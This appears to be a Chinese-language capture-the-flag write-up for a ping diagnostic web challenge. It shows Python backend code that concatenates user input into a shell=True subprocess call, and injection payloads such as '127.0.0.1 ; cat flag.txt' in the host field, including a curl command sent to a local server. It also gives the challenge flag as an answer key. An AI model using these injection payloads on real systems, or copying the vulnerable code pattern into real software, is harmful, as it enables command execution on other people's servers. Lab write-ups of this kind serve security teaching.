# 命令接龍

## 主題

這是一個網路連線診斷工具。使用者輸入主機位址後，後端會用 `ping` 測試連線，並把命令輸出顯示在頁面上。

## 漏洞

後端使用以下方式組合並執行系統命令：

```python
cmd = "ping -c 1 " + user_input
subprocess.run(cmd, shell=True, capture_output=True, text=True, timeout=5)
```

因為使用者輸入直接被拼進命令字串，而且搭配 `shell=True` 執行，所以可以透過 shell metacharacter 注入額外命令。

## 完整攻擊路徑

1. 開啟首頁，主機位址輸入 `127.0.0.1`，確認正常 ping 結果。
2. 輸入 `127.0.0.1 ; ls`，頁面會顯示目前目錄檔案，並可看到 `flag.txt`。
3. 輸入 `127.0.0.1 ; cat flag.txt`，頁面會顯示 flag。

## Flag

`AiSP{c0mm4nd_1nj3ct10n_rc3_pwn3d}`

## curl 驗證指令

```bash
curl -s -X POST http://127.0.0.1:5000/ --data-urlencode 'host=127.0.0.1 ; cat flag.txt'
```
